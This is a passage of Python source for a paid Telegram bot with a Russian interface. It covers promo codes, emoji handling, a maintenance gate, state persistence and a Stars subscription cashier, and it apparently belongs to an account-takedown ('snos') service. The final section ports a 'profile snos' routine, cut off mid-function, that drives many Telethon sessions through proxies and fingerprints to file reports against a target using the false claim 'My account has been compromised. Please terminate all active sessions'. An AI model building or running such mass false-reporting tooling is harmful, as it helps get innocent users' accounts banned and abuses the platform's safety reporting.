    if d["codes"].pop(code, None) is not None:
        _promo_save(d)
        await msg.answer(_cx(f"🗑 <code>{html_mod.escape(code)}</code> удалён"),
                         parse_mode=ParseMode.HTML)
    else:
        await msg.answer(_cx("🔴 код не найден"), parse_mode=ParseMode.HTML)


@router.callback_query()
async def stale_cb(cb: CallbackQuery, state: FSMContext):
    # Known flow buttons are routed by data even with a stale/missing state —
    # they must never fall through into the "expired session" dead end.
    d0 = cb.data or ""
    if d0.startswith("txt:"):
        await state.set_state(Report.text_choice)
        if d0 == "txt:custom":
            await txt_custom(cb, state)
        else:
            await txt_ai(cb, state)
        return
    if d0.startswith("tier:"):
        await fb_tier(cb, state)
        return
    if d0.startswith("method:"):
        await fb_method(cb, state)
        return
    if d0.startswith("confirm:"):
        await fb_confirm(cb, state)
        return
    if d0.startswith("reason:"):
        await state.set_state(Report.reason)
        await got_reason(cb, state)
        return
    if d0 == "skip_comment":
        await state.set_state(Report.comment)
        await skip_comment(cb, state)
        return
    if d0 in ("cmt:custom", "cmt:auto", "cmt:menu", "cmt:back"):
        await state.set_state(Report.comment)
        if d0 == "cmt:custom":
            await cmt_custom(cb, state)
        elif d0 == "cmt:auto":
            await cmt_auto(cb, state)
        elif d0 == "cmt:menu":
            await cmt_menu(cb, state)
        else:
            await cmt_back(cb, state)
        return
    # a press on a screen whose flow state is gone: pull the persisted
    # state back live, re-render its screen — dead screens stop dead-ending
    try:
        d = cb.data or ""
        if _REPORT_CB_RE.match(d):
            dp = globals().get("_DP")
            ent = await _fsm_last_entry(cb.from_user.id)
            if dp is not None:
                from aiogram.fsm.storage.base import StorageKey
                from aiogram.fsm.storage.memory import MemoryStorageRecord
                key = StorageKey(
                    bot_id=int((ent or {}).get("bot_id") or 0)
                    or int(getattr(_BOT, "id", 0) or 0),
                    chat_id=cb.from_user.id, user_id=cb.from_user.id)
                live = dp.storage.storage.get(key)
                live_state = getattr(live, "state", None)
                if live_state:
                    # a real flow is live — this press came from a dead
                    # screen; re-render the live flow's current screen
                    ent = {"state": live_state,
                           "data": getattr(live, "data", None) or {},
                           "bot_id": key.bot_id}
                elif ent:
                    dp.storage.storage[key] = MemoryStorageRecord(
                        state=ent.get("state"), data=ent.get("data") or {})
                    try:
                        dp.storage._flush()
                    except Exception:
                        pass
                if ent:
                    await _fsm_render_state(cb, ent)
                    try:
                        await push_send_log(
                            "Flow resurrected",
                            [f"\U0001f464 {html_mod.escape(cb.from_user.full_name or '?')} "
                             f"(<code>{cb.from_user.id}</code>)",
                             f"\U0001f501 <code>{html_mod.escape(ent.get('state') or '?')}</code> ← "
                             f"<code>{html_mod.escape(d)}</code>"])
                    except Exception:
                        pass
                    await cb.answer("✅ Флоу восстановлен — жми кнопку на новом сообщении",
                                    show_alert=True)
                    return
    except Exception as e:
        log.warning("stale revive failed: %s", e)
    try:
        await push_send_log(
            "Stale callback",
            [f"\U0001f464 {html_mod.escape(cb.from_user.full_name or '?')} "
             f"(<code>{cb.from_user.id}</code>)",
             f"\U0001f518 <code>{html_mod.escape(cb.data or '?')}</code>"])
    except Exception:
        pass
    await cb.answer("\u26a0\ufe0f \u0421\u0435\u0441\u0441\u0438\u044f \u0438\u0441\u0442\u0435\u043a\u043b\u0430. /start", show_alert=True)


# ── maintenance gate ────────────────────────────────────────
# Every non-admin user gets "under maintenance" on ANY action (/start,
# buttons, text); the boss (8661362112) and ADMIN_ID env keep full access.
# Switch off with MAINTENANCE=0 env (GitHub secret / .env).

# ── premium custom emoji (pack: t.me/addemoji/tgmacicons) ──
_CUSTOM_EMOJI = {
    '⚡': '5456140674028019486',
    '⚡️': '5456140674028019486',
    '🚀': '5456140674028019486',
    '☄': '5224607267797606837',
    '⛔': '5260293700088511294',
    '⛔️': '5260293700088511294',
    '🚫': '5240241223632954241',
    '❗': '5274099962655816924',
    '❗️': '5274099962655816924',
    '‼': '5440660757194744323',
    '⁉': '5314504236132747481',
    '❓': '5436113877181941026',
    '⚠': '5447644880824181073',
    '⚠️': '5447644880824181073',
    '🌐': '5447410659077661506',
    '💬': '5443038326535759644',
    '💭': '5467538555158943525',
    '📊': '5231200819986047254',
    '📈': '5244837092042750681',
    '📉': '5246762912428603768',
    '✔': '5206607081334906820',
    '✅': '5206607081334906820',
    '❌': '5210952531676504517',
    '🔔': '5458603043203327669',
    '🔕': '5458603043203327669',
    '📣': '5424818078833715060',
    '🗣': '5460795800101594035',
    '🔍': '5231012545799666522',
    '🔎': '5231012545799666522',
    '🛡': '5251203410396458957',
    '🔗': '5271604874419647061',
    '💻': '5282843764451195532',
    '🖥': '5282843764451195532',
    '©': '5323442290708985472',
    'ℹ': '5334544901428229844',
    'ℹ️': '5334544901428229844',
    '👍': '5337080053119336309',
    '❤': '5337080053119336309',
    '❤️': '5337080053119336309',
    '💕': '5337080053119336309',
    '⏸': '5359543311897998264',
    '💯': '5341498088408234504',
    '🔄': '5375338737028841420',
    '🔝': '5415655814079723871',
    '⬆': '5415655814079723871',
    '⬆️': '5415655814079723871',
    '⬇': '5406745015365943482',
    '⬇️': '5406745015365943482',
    '🆕': '5382357040008021292',
    '🔜': '5440621591387980068',
    '⏳': '5386367538735104399',
    '⌛': '5440621591387980068',
    '🕐': '5440621591387980068',
    '🕒': '5440621591387980068',
    '📍': '5391032818111363540',
    '🗺': '5391032818111363540',
    '➕': '5397916757333654639',
    '➡': '5416117059207572332',
    '➡️': '5416117059207572332',
    '▶': '5264919878082509254',
    '🔴': '5411225014148014586',
    '🟢': '5416081784641168838',
    '🔥': '5424972470023104089',
    '💥': '5276032951342088188',
    '💰': '5409048419211682843',
    '💵': '5409048419211682843',
    '💲': '5409048419211682843',
    '💸': '5233326571099534068',
    '💶': '5233326571099534068',
    '💷': '5290017777174722330',
    '💱': '5402186569006210455',
    '🎙': '5294339927318739359',
    '🎤': '5294339927318739359',
    '🤫': '5431609822288033666',
    '👎': '5449875686837726134',
    '👀': '5210956306952758910',
    '🙂': '5461117441612462242',
    '🙃': '5461117441612462242',
    '📎': '5305265301917549162',
    '🖇': '5305265301917549162',
    '⚙': '5341715473882955310',
    '⚙️': '5341715473882955310',
    '🔧': '5341715473882955310',
    '🔒': '5296369303661067030',
    '🔓': '5296369303661067030',
    '🔐': '5296369303661067030',
    '🎮': '5361741454685256344',
    '🔈': '5388632425314140043',
    '🔊': '5388632425314140043',
    '☀': '5402477260982731644',
    '☀️': '5402477260982731644',
    '☁': '5399913388845322366',
    '☁️': '5399913388845322366',
    '🌙': '5449569374065152798',
    '❄': '5449449325434266744',
    '🌈': '5409109841538994759',
    '🗓': '5413879192267805083',
    '📅': '5413879192267805083',
    '💡': '5422439311196834318',
    '🥇': '5440539497383087970',
    '🥈': '5447203607294265305',
    '🥉': '5453902265922376865',
    '🎵': '5463107823946717464',
    '🎶': '5463107823946717464',
    '🆓': '5406756500108501710',
    '✏': '5395444784611480792',
    '✏️': '5395444784611480792',
    '📝': '5395444784611480792',
    '🚨': '5395695537687123235',
    '🏠': '5416041192905265756',
    '🚩': '5460755126761312667',
    '🎉': '5461151367559141950',
    '🎊': '5461151367559141950',
    '💎': '5427168083074628963',
    '⭐': '5438496463044752972',
    '⭐️': '5438496463044752972',
    '🌟': '5438496463044752972',
    '✨': '5325547803936572038',
    '👑': '5217822164362739968',
    '🗑': '5445267414562389170',
    '🔖': '5222444124698853913',
    '🎟': '5222444124698853913',
    '📕': '5222444124698853913',
    '📖': '5222444124698853913',
    '📚': '5222444124698853913',
    '✉': '5253742260054409879',
    '✉️': '5253742260054409879',
    '📩': '5253742260054409879',
    '🛍': '5229064374403998351',
    '🕯': '5451882707875276247',
    '🆒': '5222079954421818267',
    '🥸': '5391112412445288650',
    '🤡': '5269531045165816230',
    '📌': '5397782960512444700',
    '🇷🇺': '5231449120635370684',
    '🖊': '5395444784611480792',
    '👤': '5461117441612462242',
    '👥': '5461117441612462242',
    '📱': '5443038326535759644',
}

# tgmacicons, harvested from Telegram by tools/emoji_pack.py. The hand-kept
# map above is a different pack: it stays only as a fallback for the chars this
# one does not carry, so nothing that renders today goes plain.
_PACK_FILE = Path(__file__).parent / "emoji_pack.json"


def _load_pack() -> dict:
    try:
        j = json.loads(_PACK_FILE.read_text(encoding="utf-8"))
        return {str(k): str(v) for k, v in (j.get("emoji") or {}).items() if v}
    except Exception:
        return {}


_PACK_EMOJI = _load_pack()
for _k, _v in _PACK_EMOJI.items():
    _CUSTOM_EMOJI[_k] = _v
    # the pack spells some chars with a variation selector (⚡️) while the
    # source text uses the bare char (⚡); both must land on the same id
    _bare = _k.replace("\ufe0f", "")
    if _bare and _bare not in _PACK_EMOJI:
        _CUSTOM_EMOJI[_bare] = _v

# chars the pack has no glyph for, drawn with a pack neighbour so a promo
# title never falls back to another pack's artwork
for _alias, _src in {"🎟": "🔖"}.items():
    if _src in _PACK_EMOJI:
        _PACK_EMOJI[_alias] = _PACK_EMOJI[_src]
        _CUSTOM_EMOJI[_alias] = _PACK_EMOJI[_src]

# the bot's own mono pack wins over the harvested ids: it is ours, drawn for
# exactly these glyphs, and published under arch_v3_mono_by_<bot>
_MONO_FILE = Path(__file__).parent / "icons" / "custom_emoji_ids.json"


def _load_mono() -> dict:
    try:
        j = json.loads(_MONO_FILE.read_text(encoding="utf-8"))
        return {str(k): str(v) for k, v in j.items() if v}
    except Exception:
        return {}


_MONO_EMOJI = _load_mono()

# Only our own artwork may reach a screen. The legacy tgmacicons ids were
# harvested from someone else's pack; legacy glyphs get an id from the mono
# neighbour below so no button or line silently renders foreign artwork.
# Flags are deliberately absent: they stay plain Unicode.
_ALIAS_GLYPH = {
    "🪞": "👻", "🔐": "🔒", "✍": "✏️", "📨": "✉️", "🔍": "🔎",
    "🧬": "🧾", "🏦": "💳", "👥": "👤", "📋": "🧾", "📥": "📦",
    "📲": "📱", "🎉": "🏅", "💀": "👻", "📡": "📣", "🔌": "⚙️",
    "🧷": "🔗", "⏱": "⏳", "❎": "❌", "🔪": "⛔", "🛠": "⚙️",
    "🩺": "💊", "©": "📄", "№": "🧾", "☀": "⭐️", "☁": "⚪",
    "✓": "✅", "❓": "❗", "❤": "💋", "⬆": "↗️", "⬇": "↗️",
    "🎖": "🏅", "🎭": "👤", "💡": "⭐️", "💥": "💢", "💸": "💰",
    "📈": "📊", "📎": "🔗", "📤": "📦", "📧": "✉️", "🔔": "📣",
    "🔞": "⛔", "🔥": "💢", "🖼": "📄", "🚨": "⚠️", "🛰": "📣",
    "🥇": "🏅", "🥈": "🏅", "🥉": "🏅", "⌛": "⏳", "⏰": "⏳",
    "⏸": "⏭", "▶": "➡️", "◀": "⬅️", "☄": "🚀", "⚰": "👻",
    "✗": "❌", "✨": "⭐️", "❄": "⚪", "🆒": "✅", "🆓": "✅",
    "🆔": "🧾", "🆕": "➕", "🌈": "🌍", "🌙": "⏳", "🌟": "⭐️",
    "🎊": "🏅", "🎙": "📣", "🎤": "📣", "🎮": "🎲", "🎵": "🎲",
    "🎶": "🎲", "🏛": "🌍", "🏠": "🌍", "👍": "✅", "👎": "❌",
    "💕": "💋", "💣": "💢", "💭": "💬", "💯": "🏅", "💱": "💰",
    "💲": "💰", "💵": "💰", "💶": "💰", "💷": "💰", "📉": "📊",
    "📌": "🔖", "📍": "🔖", "📕": "📄", "📖": "📄", "📚": "📄",
    "📟": "📱", "📩": "✉️", "📫": "✉️", "🔈": "📣", "🔊": "📣",
    "🔑": "🔒", "🔘": "⚪", "🔜": "⏭", "🔝": "↗️", "🔧": "⚙️",
    "🔻": "⛔", "🕐": "🕒", "🕯": "⏳", "🖇": "🔗", "🖊": "✏️",
    "🖥": "💻", "🗜": "⚙️", "🗣": "📣", "🗺": "🌍", "🙂": "👤",
    "🙃": "👤", "🚩": "🚫", "🛍": "🎁", "🤡": "🤖", "🤫": "🤖",
    "🥸": "🤖", "🧝": "👤", "🧰": "⚙️", "🧿": "🛡", "ℹ": "🧾",
    "↔": "🔁", "⏲": "⏳", "⚽": "🎲", "⛓": "🔗", "✈": "🚀",
    "✋": "👤", "🎟": "🎟", "⚡️": "⚡", "⛔️": "⛔", "❗️": "❗",
}

# rebuild: a foreign id never survives, whatever the old pack had
_CUSTOM_EMOJI = {}
for _glyph, _target in _ALIAS_GLYPH.items():
    _id = (_MONO_EMOJI.get(_target)
           or _MONO_EMOJI.get(_target.replace("\ufe0f", "")))
    if not _id:
        continue
    _CUSTOM_EMOJI[_glyph] = _id
    _CUSTOM_EMOJI.setdefault(_glyph + "\ufe0f", _id)
for _k, _v in _MONO_EMOJI.items():
    _CUSTOM_EMOJI[_k] = _v
    _bare = _k.replace("\ufe0f", "")
    if _bare:
        _CUSTOM_EMOJI.setdefault(_bare, _v)


def _cx(text: str, html: bool = True) -> str:
    """Wrap emoji into <tg-emoji> entities of the bot's own pack.

    Only for text sent with parse_mode=HTML: pass html=False for plain-text
    sends. Code and pre blocks are left alone -- entities can't nest there.
    """
    if not html or not _CUSTOM_EMOJI or "<tg-emoji" in text:
        return text
    out, pos = [], 0
    for m in re.finditer(r"<(pre|code)>.*?</\1>", text, re.S):
        out.append(_cx_wrap(text[pos:m.start()]))
        out.append(m.group(0))
        pos = m.end()
    out.append(_cx_wrap(text[pos:]))
    return "".join(out)


def _cx_wrap(text: str) -> str:
    if not text:
        return text
    return _CX_RE.sub(
        lambda m: (f'<tg-emoji emoji-id="{_CUSTOM_EMOJI[m.group(0)]}">'
                   f"{m.group(0)}</tg-emoji>"), text)


def _lead_emoji(text: str) -> str:
    m = _CX_RE.match(text or "")
    return m.group(0) if m else ""


def _btn(text: str, **kw):
    """Inline button that carries the pack glyph as its icon, not in the label.

    Older aiogram builds have no icon/style fields on the button, so anything
    the installed version does not know is dropped instead of raising.
    """
    glyph = _lead_emoji(text)
    gid = _CUSTOM_EMOJI.get(glyph) if glyph else None
    if gid:
        kw.setdefault("icon_custom_emoji_id", gid)
        text = text[len(glyph):].lstrip()
    for field in ("icon_custom_emoji_id", "style"):
        if field in kw and field not in _BTN_FIELDS:
            kw.pop(field)
    return InlineKeyboardButton(text=text, **kw)


_BTN_FIELDS = set(getattr(InlineKeyboardButton, "model_fields", {}) or {})


_CX_RE = re.compile(
    "|".join(re.escape(k) for k in sorted(_CUSTOM_EMOJI, key=len, reverse=True))
) if _CUSTOM_EMOJI else re.compile(r"(?!)")


MAINTENANCE_ADMIN_IDS = {int(ADMIN_ID)} if ADMIN_ID.isdigit() else set()
# the owner must never be locked out of his own bot by a missing or wrong
# ADMIN_ID secret, so the boss id is always in the pass list
BOSS_ID = 8661362112
MAINTENANCE_ADMIN_IDS.add(BOSS_ID)


def _make_maintenance_gate():
    on = os.getenv("MAINTENANCE", "1") != "0"
    ids = set(MAINTENANCE_ADMIN_IDS)
    if ADMIN_ID:
        try:
            ids.add(int(ADMIN_ID))
        except ValueError:
            pass
    # a maintenance notice on every message turns into a flood loop the moment
    # one user spams: answer the same person at most once per window
    notice_gap = 30.0
    last_notice: dict[int, float] = {}

    def _may_notice(uid) -> bool:
        now = time.time()
        if now - last_notice.get(uid, 0.0) < notice_gap:
            return False
        if len(last_notice) > 512:
            for k in [k for k, v in last_notice.items() if now - v > notice_gap]:
                last_notice.pop(k, None)
        last_notice[uid] = now
        return True

    log.info("maintenance gate: %s, admins=%s", "on" if on else "off",
             sorted(ids))
    text = ("\U0001f6e0 \u0411\u043e\u0442 \u043d\u0430 \u0442\u0435\u0445\u043d\u0438\u0447\u0435\u0441\u043a\u0438\u0445 \u0440\u0430\u0431\u043e\u0442\u0430\u0445. "
            "\u0421\u043a\u043e\u0440\u043e \u043e\u0442\u043a\u0440\u043e\u0435\u0442\u0441\u044f \u2014 \u0437\u0430\u0433\u043b\u044f\u043d\u0438 \u0447\u0443\u0442\u044c \u043f\u043e\u0437\u0436\u0435.")

    async def _gate(handler, event, data):
        if not on:
            return await handler(event, data)
        # business updates belong to the business account's own chats: the
        # maintenance switch is about the bot's user base, not its customers
        if (getattr(event, "business_connection", None) is not None
                or getattr(event, "business_message", None) is not None):
            return await handler(event, data)
        if event.message is not None:
            uid = getattr(getattr(event.message, "from_user", None), "id", None)
            if uid in ids:
                return await handler(event, data)
            if _may_notice(uid):
                try:
                    await event.message.answer(
                        _cx(text), parse_mode=ParseMode.HTML)
                except Exception as e:
                    log.debug("maintenance notice failed: %s", e)
            return
        if event.callback_query is not None:
            uid = getattr(getattr(event.callback_query, "from_user", None),
                          "id", None)
            if uid in ids:
                return await handler(event, data)
            if _may_notice(uid):
                try:
                    await event.callback_query.answer(text, show_alert=True)
                except Exception as e:
                    log.debug("maintenance cb-notice failed: %s", e)
            return
        return  # other update types from non-admins: held silently

    return _gate



# ── fsm persistence: flows survive restarts ─────────────
FSM_FILE = Path(__file__).parent / "fsm_state.json"


class PersistStorage(MemoryStorage):
    """MemoryStorage with instant persistence: every state/data change is
    flushed to FSM_FILE and committed to the repo, so restarts and
    deploys resume user flows instead of killing them."""

    def _flush(self) -> None:
        try:
            entries = []
            for k, rec in self.storage.items():
                st = getattr(rec, "state", None)
                dat = getattr(rec, "data", None) or {}
                if st is None and not dat:
                    continue
                entries.append({
                    "bot_id": k.bot_id, "chat_id": k.chat_id,
                    "user_id": k.user_id,
                    "thread_id": getattr(k, "thread_id", 0) or 0,
                    "biz": getattr(k, "business_connection_id", None) or "",
                    "destiny": getattr(k, "destiny", "default") or "default",
                    "state": getattr(st, "state", st) if st is not None else None,
                    "data": dat,
                })
            text = json.dumps({"v": 1, "entries": entries},
                              ensure_ascii=False, default=str)
            try:
                if FSM_FILE.exists() and FSM_FILE.read_text(
                        encoding="utf-8") == text:
                    return
            except Exception:
                pass
            FSM_FILE.write_text(text, encoding="utf-8")
            commit_file_to_repo("fsm_state.json", "fsm update", cooldown=15)
        except Exception as e:
            log.warning("fsm flush failed: %s", e)

    async def set_state(self, key, state=None):
        await super().set_state(key, state)
        self._flush()

    async def set_data(self, key, data):
        await super().set_data(key, data)
        self._flush()

    async def update_data(self, key, data):
        r = await super().update_data(key, data)
        self._flush()
        return r




def fsm_restore(bot=None) -> None:
    try:
        if not FSM_FILE.exists():
            return
        j = json.loads(FSM_FILE.read_text(encoding="utf-8"))
        dp = globals().get("_DP")
        if dp is None:
            return
        from aiogram.fsm.storage.base import StorageKey
        from aiogram.fsm.storage.memory import MemoryStorageRecord
        bid = getattr(bot, "id", None)
        n = 0
        for e in j.get("entries", []):
            try:
                if bid and e.get("bot_id") != bid:
                    continue
                kw = {"bot_id": e["bot_id"], "chat_id": e["chat_id"],
                      "user_id": e["user_id"]}
                if e.get("thread_id"):
                    kw["thread_id"] = e["thread_id"]
                if e.get("biz"):
                    kw["business_connection_id"] = e["biz"]
                if e.get("destiny") and e["destiny"] != "default":
                    kw["destiny"] = e["destiny"]
                key = StorageKey(**kw)
            except Exception:
                continue
            if key in dp.storage.storage:
                continue   # live state wins over the persisted snapshot
            dp.storage.storage[key] = MemoryStorageRecord(
                state=e.get("state"), data=e.get("data") or {})
            n += 1
        if n:
            log.info("fsm restored: %d flows", n)
    except Exception as e:
        log.warning("fsm restore failed: %s", e)


# ── global error surface ────────────────────────────────
@router.errors()
async def on_handler_error(ev) -> bool:
    """Never leave a button press without an answer: a silent handler looks
    like a dead bot to the user."""
    e = getattr(ev, "exception", None)
    log.error("handler error: %r", e)
    upd = getattr(ev, "update", None)
    cq = getattr(upd, "callback_query", None)
    if cq is not None:
        try:
            await cq.answer("⚠️ сбой на сервере, попробуй ещё раз", show_alert=False)
        except Exception:
            pass
    return True


# ── run ─────────────────────────────────────────────────
# ── ArchV3Bot cashier mode: stars land on @ArchV3Bot ─────
# ARCH_CASHIER=1 → snoser.py runs a tiny stars-only bot on the ARCH token:
# deep link ?start=buy_xtr_<plan> → XTR invoice → successful_payment writes
# star_orders.json to the repo. The MAIN bot polls that file and activates
# the plans — the purchase is granted from the other bot.
ARCH_CASHIER = (os.getenv("ARCH_CASHIER", "").strip() == "1")
STAR_ORDERS_FILE = Path(__file__).parent / "star_orders.json"
ARCH_BOT_USERNAME = (os.getenv("ARCH_BOT_USERNAME", "").strip()
                     or "ArchV3Bot")


def _star_orders_local() -> list:
    try:
        j = json.loads(STAR_ORDERS_FILE.read_text(encoding="utf-8"))
        return j.get("orders") or []
    except Exception:
        return []


async def star_orders_read() -> list:
    txt = await store._gh_get_text("star_orders.json")
    if txt:
        try:
            return json.loads(txt).get("orders") or []
        except Exception:
            pass
    return _star_orders_local()


async def star_orders_write(orders: list, msg: str) -> bool:
    txt = json.dumps({"orders": orders}, ensure_ascii=False, indent=1)
    ok = await store._gh_put_text("star_orders.json", txt, msg)
    try:
        STAR_ORDERS_FILE.write_text(txt, encoding="utf-8")
    except Exception:
        pass
    return ok


cashier_router = Router(name="cashier")


@cashier_router.message(CommandStart())
async def cashier_start(msg: Message, state: FSMContext):
    """cashier stays SILENT — /start produces no answer at all."""
    return


@cashier_router.callback_query(F.data.startswith("sub:buy:xtr:"))
async def cashier_buy(cb: CallbackQuery):
    """Old plan buttons: silent ack, no invoice (links come from the main bot)."""
    await cb.answer()
    return


@cashier_router.pre_checkout_query()
async def cashier_pre_checkout(q: PreCheckoutQuery):
    """Stars invoice per user+plan — nothing to verify, approve in 10s."""
    await q.answer(ok=True)


@cashier_router.message(F.successful_payment)
async def cashier_paid(msg: Message):
    """Record the payment ONLY — no user message, no log-chat message."""
    sp = msg.successful_payment
    try:
        _, pk, uid_s = (sp.invoice_payload or "").split(":")
        uid = int(uid_s)
    except Exception:
        log.warning("cashier payload broken: %r", sp.invoice_payload)
        return
    pk = plan_key(pk)
    orders = await star_orders_read()
    orders.append({"uid": uid, "plan": pk, "amount": sp.total_amount,
                   "ts": time.time(), "done": False})
    await star_orders_write(orders, f"star order {uid} {pk}")
    bump_pay_stats(uid, pk, "stars", float(sp.total_amount or 0), "XTR")
    commit_file_to_repo("pay_stats.json", "pay stats: stars (cashier)",
                        cooldown=0)


async def star_orders_grant_loop():
    """MAIN-bot side: poll star_orders.json and activate paid plans."""
    await asyncio.sleep(20)
    while True:
        try:
            orders = await star_orders_read()
            todo = [o for o in orders if isinstance(o, dict)
                    and not o.get("done")]
            if todo:
                changed = False
                for o in todo:
                    uid, pk = int(o.get("uid", 0) or 0), o.get("plan", "")
                    pk = plan_key(pk)
                    if pk not in SUB_PLANS:
                        o["done"] = True
                        o["note"] = "bad plan"
                        changed = True
                        continue
                    subs = load_subs()
                    try_activate_plan(subs, uid, pk)
                    bump_pay_stats(uid, pk, "stars",
                                   float(o.get("amount") or 0), "XTR")
                    commit_file_to_repo("pay_stats.json",
                                        "pay stats: stars grant", cooldown=0)
                    o["done"] = True
                    o["granted_ts"] = time.time()
                    changed = True
                    s, until = sub_quality(subs, uid)
                    try:
                        await _BOT.send_message(
                            uid,
                            _cx(bq(f"<b>{NAME}</b> — ⭐ Подписка ок")
                                + f"\n\n✅ Состояние: <b>{s}</b> ({until})\n"
                                  "Можно пользоваться!"),
                            parse_mode=ParseMode.HTML)
                    except Exception:
                        pass
                    await push_send_log(
                        "Оплата (Stars)",
                        [f"✅ <code>{uid}</code> — план <b>{pk}</b> выдан "
                         f"({o.get('amount')}⭐, касса @{ARCH_BOT_USERNAME})"])
                if changed:
                    await star_orders_write(orders, "star orders granted")
        except Exception as e:
            log.warning("star orders loop: %s", e)
        await asyncio.sleep(40)


async def cashier_main():
    if not BOT_TOKEN:
        log.error("cashier: BOT_TOKEN (ARCH token) missing")
        return
    async def _silent_log(title: str, lines: list) -> None:
        pass
    globals()["push_send_log"] = _silent_log   # zero Telegram output from cashier
    dp = Dispatcher()
    dp.include_router(cashier_router)
    log.info("%s cashier mode starting...", NAME)
    while True:
        bot = Bot(token=BOT_TOKEN)
        try:
            globals()["_BOT"] = bot
            store.init(bot, BOT_TOKEN)
            await dp.start_polling(bot)
            break
        except TelegramNetworkError:
            try:
                await bot.session.close()
            except Exception:
                pass
            await asyncio.sleep(5)
        except Exception as e:
            log.error("cashier polling crashed: %s — retry in 5s", e)
            try:
                await bot.session.close()
            except Exception:
                pass
            await asyncio.sleep(5)


# ── stateless stars: invoice links + transaction poller ────
# The cashier token alone is enough: createInvoiceLink issues an XTR payment
# link owned by @ArchV3Bot (stars land on its balance), and
# getStarTransactions exposes source.invoice_payload + source.user.id, so
# the MAIN bot grants plans without any live cashier process or order file.
ARCH_TOKEN = os.getenv("ARCH_BOT_TOKEN", "").strip()
_star_link_cache: dict[tuple[int, str], tuple[str, float]] = {}


async def arch_api(method: str, params: dict | None = None) -> dict:
    """Call the cashier bot's Bot API directly (no polling process needed)."""
    if not ARCH_TOKEN:
        return {}
    url = f"https://api.telegram.org/bot{ARCH_TOKEN}/{method}"
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as s:
            if params:
                async with s.post(url, json=params) as r:
                    j = await r.json(content_type=None)
            else:
                async with s.get(url) as r:
                    j = await r.json(content_type=None)
        return j if j and j.get("ok") else {}
    except Exception as e:
        log.warning("arch_api %s: %s", method, e)
        return {}


async def arch_star_link(pk: str, uid: int) -> str:
    """One-click XTR invoice link issued by @ArchV3Bot — its balance gets the stars."""
    key = (uid, pk)
    hit = _star_link_cache.get(key)
    if hit and time.time() - hit[1] < 300:
        return hit[0]
    pl = SUB_PLANS.get(pk) or SUB_PLANS["d30"]
    j = await arch_api("createInvoiceLink", {
        "title": f"{NAME} — {pl['label']}"[:32],
        "description": f"Оплата доступа: {pl['label']}"[:255],
        "payload": f"star:{pk}:{uid}",
        "currency": "XTR",
        "provider_token": "",
        "prices": [{"label": pl["label"][:32],
                    "amount": STARS_PRICES.get(pk, 400)}],
    })
    link = (j.get("result") or "") if isinstance(j.get("result"), str) else ""
    if link:
        _star_link_cache[key] = (link, time.time())
    return link


STAR_PAID_FILE = Path(__file__).parent / "star_paid.json"


def _star_paid_local() -> list:
    try:
        j = json.loads(STAR_PAID_FILE.read_text(encoding="utf-8"))
        return j.get("ids") or []
    except Exception:
        return []


async def star_paid_read() -> list:
    txt = await store._gh_get_text("star_paid.json")
    if txt:
        try:
            return json.loads(txt).get("ids") or []
        except Exception:
            pass
    return _star_paid_local()


async def star_paid_write(ids: list) -> None:
    txt = json.dumps({"ids": ids[-500:]}, ensure_ascii=False, indent=1)
    await store._gh_put_text("star_paid.json", txt, "stars paid dedupe")
    try:
        STAR_PAID_FILE.write_text(txt, encoding="utf-8")
    except Exception:
        pass


async def star_tx_grant_loop():
    """Watch @ArchV3Bot's incoming XTR transactions; grant plans here."""
    await asyncio.sleep(10)
    last_bal = None
    while True:
        try:
            if not ARCH_TOKEN:
                log.warning("stars: ARCH_BOT_TOKEN missing — tx poll idle")
            else:
                j = await arch_api("getStarTransactions", {"limit": 100})
                txs = ((j.get("result") or {}).get("transactions") or [])
                paid = await star_paid_read()
                seen = set(paid)
                new_ids = []
                for tx in txs:
                    tid = str(tx.get("id") or "")
                    src = tx.get("source") or {}
                    pay = src.get("invoice_payload") or ""
                    if (not tid or tid in seen
                            or src.get("type") != "user"
                            or src.get("transaction_type") != "invoice_payment"
                            or not pay.startswith("star:")):
                        continue
                    try:
                        _, pk, uid_s = pay.split(":")
                        uid = int(uid_s)
                    except Exception:
                        continue
                    pk = plan_key(pk)
                    if pk not in SUB_PLANS:
                        continue
                    subs = load_subs()
                    try_activate_plan(subs, uid, pk)
                    bump_pay_stats(uid, pk, "stars",
                                   int(tx.get("amount") or 0), "XTR")
                    commit_file_to_repo("pay_stats.json",
                                        "pay stats: stars tx", cooldown=0)
                    seen.add(tid)
                    new_ids.append(tid)
                    s, until = sub_quality(subs, uid)
                    try:
                        await _BOT.send_message(
                            uid,
                            _cx(bq(f"<b>{NAME}</b> — ⭐ Подписка ок")
                                + f"\n\n✅ Состояние: <b>{s}</b> ({until})\n"
                                  "Можно пользоваться!"),
                            parse_mode=ParseMode.HTML)
                    except Exception:
                        pass
                    await push_send_log(
                        "Оплата (Stars)",
                        [f"✅ <code>{uid}</code> — план <b>{pk}</b> "
                         f"({tx.get('amount')}⭐) · "
                         f"<code>{html_mod.escape(tid)}</code> · "
                         f"касса @{ARCH_BOT_USERNAME}"])
                if new_ids:
                    await star_paid_write(paid + new_ids)
                bj = await arch_api("getMyStarBalance", {})
                bal = (bj.get("result") or {}).get("balance")
                if bal is not None and bal != last_bal:
                    last_bal = bal
                    await push_send_log(
                        "Касса @ArchV3Bot",
                        [f"⭐ баланс: <b>{bal}</b>"])
        except Exception as e:
            log.warning("star tx loop: %s", e)
        await asyncio.sleep(30)


# ── profile snos port: "Other -> Misc -> text" via ReportRequest(id=[]) ──
# Source: profile_snos.py supplied by the operator. No external imports;
# sessions ride our fingerprints, sticky proxies, locks and ledger rationing.
PROFILE_REPORT_TEXT = ("My account has been compromised. Please terminate "
                       "all active sessions immediately to protect my data.")
PROFILE_BATCH = 10


async def _profile_find_option(client, peer, keyword_ru: str,
                               keyword_en: str, prev: bytes = b''):
    from telethon.tl.functions.messages import ReportRequest
    try:
        r = await client(ReportRequest(peer=peer, id=[], option=prev,
                                       message=''))
        opts = getattr(r, "options", None) or []
        if not opts:
            return None
        for opt in opts:
            txt = (getattr(opt, "text", "") or "").lower()
            if keyword_ru in txt or keyword_en in txt:
                return opt.option
        return opts[-1].option
    except Exception:
        return None


async def _peer_for(client, target: str,
                    fallback: tuple[int, int] | None = None):
    """Resolve the target; if this account cannot resolve usernames
    (limited account returns USERNAME_NOT_OCCUPIED), fall back to the
    id/access_hash pair scouted by another session."""
    try:
        entity = await client.get_entity(target)
        return await client.get_input_entity(entity), (entity.id,
                                                       entity.access_hash)
    except Exception:
        if fallback:
            return InputPeerUser(fallback[0], fallback[1]), fallback
        raise


async def _profile_options(client, target: str,
                           fallback: tuple[int, int] | None = None):
